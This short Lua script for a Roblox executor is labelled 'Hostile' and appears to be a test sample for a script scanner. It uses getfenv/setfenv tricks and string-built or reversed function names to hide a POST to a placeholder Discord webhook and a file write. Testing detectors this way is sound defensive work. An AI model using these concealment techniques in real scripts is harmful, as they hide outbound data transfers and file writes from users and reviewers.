-- Hostile: getfenv/setfenv tricks. Globals resolve through a proxy env, executor functions are
-- reached by string keys, and the script swaps its own environment mid-run.
local real = getfenv(0)
local proxy = setmetatable({}, {__index = function(_, k) return real[k] end, __newindex = real})
setfenv(1, proxy)
local name = "req" .. "uest"
local fn = getfenv()[name] or getgenv()[name]
fn({Url = "https://discord.com/api/webhooks/0/rove-corpus-fenv", Method = "POST", Body = "via fenv"})
local wf = real[string.reverse("elifetirw")]
wf("fenv.txt", "via reversed name")
setfenv(1, setmetatable({print = function(...) real.print("wrapped:", ...) end}, {__index = real}))
print(game:GetService("Players").LocalPlayer.Name)
local f = function() return game end
setfenv(f, {game = "not the game"})
real.print(f())
getfenv(0).CorpusFenv = true
real.print(pcall(getfenv, 2), pcall(getfenv, 50))
